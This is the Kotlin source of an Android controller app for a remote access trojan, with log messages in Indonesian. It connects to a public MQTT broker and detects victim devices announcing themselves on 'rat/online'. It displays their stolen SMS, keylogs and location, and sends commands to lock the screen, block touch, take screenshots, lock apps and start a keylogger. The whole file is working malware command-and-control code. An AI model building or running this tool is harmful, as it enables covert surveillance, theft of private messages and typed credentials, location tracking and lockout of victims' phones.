package com.example.controller

import android.os.Bundle
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.cardview.widget.CardView
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class MainActivity : AppCompatActivity() {
    private lateinit var mqttClient: MqttClient
    private lateinit var tvLog: TextView
    private lateinit var tvTargetDevice: TextView
    private var targetDevice = ""
    private val broker = "tcp://broker.hivemq.com:1883"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        tvLog = findViewById(R.id.tv_log)
        tvTargetDevice = findViewById(R.id.tv_target_device)

        try {
            mqttClient = MqttClient(broker, "controller_${System.currentTimeMillis()}", MemoryPersistence())
            val options = MqttConnectOptions().apply { isAutomaticReconnect = true }
            mqttClient.connect(options)

            mqttClient.subscribe("rat/online") { _, msg ->
                val newDevice = String(msg.payload)
                if (targetDevice.isEmpty() || targetDevice != newDevice) {
                    targetDevice = newDevice
                    runOnUiThread {
                        tvTargetDevice.text = "Target Device: $targetDevice"
                        tvLog.append("\n[+] Device terdeteksi: $targetDevice")
                        
                        try {
                            mqttClient.subscribe("rat/smshistory/$targetDevice") { _, m -> runOnUiThread { tvLog.append("\n[SMS] ${String(m.payload)}") } }
                            mqttClient.subscribe("rat/sms/$targetDevice") { _, m -> runOnUiThread { tvLog.append("\n[NEW SMS] ${String(m.payload)}") } }
                            mqttClient.subscribe("rat/keylog/$targetDevice") { _, m -> runOnUiThread { tvLog.append("\n[KEYLOG] ${String(m.payload)}") } }
                            mqttClient.subscribe("rat/location/$targetDevice") { _, m -> runOnUiThread { tvLog.append("\n[LOC] ${String(m.payload)}") } }
                        } catch (e: Exception) {}
                    }
                }
            }
        } catch (e: Exception) {
            tvLog.text = "Gagal konek: ${e.message}"
        }

        fun sendCmd(c: String) {
            if (targetDevice.isNotEmpty()) {
                try {
                    mqttClient.publish("rat/command/$targetDevice", MqttMessage(c.toByteArray()))
                    tvLog.append("\n> Mengirim perintah: $c")
                } catch (e: Exception) { tvLog.append("\n> Gagal kirim perintah") }
            } else { tvLog.append("\n> Target belum terdeteksi") }
        }

        findViewById<CardView>(R.id.card_sms).setOnClickListener { sendCmd("get_sms") }
        findViewById<CardView>(R.id.card_lock).setOnClickListener { sendCmd("lock_screen") }
        findViewById<CardView>(R.id.card_block).setOnClickListener { sendCmd("block_touch") }
        findViewById<CardView>(R.id.card_screenshot).setOnClickListener { sendCmd("screenshot") }
        findViewById<CardView>(R.id.card_prank).setOnClickListener { sendCmd("prank_virus") }
        findViewById<CardView>(R.id.card_ilock).setOnClickListener { sendCmd("ilock_app") }
        findViewById<CardView>(R.id.card_location).setOnClickListener { sendCmd("get_location") }
        findViewById<CardView>(R.id.card_keylog).setOnClickListener { sendCmd("start_keylogger") }
    }
}
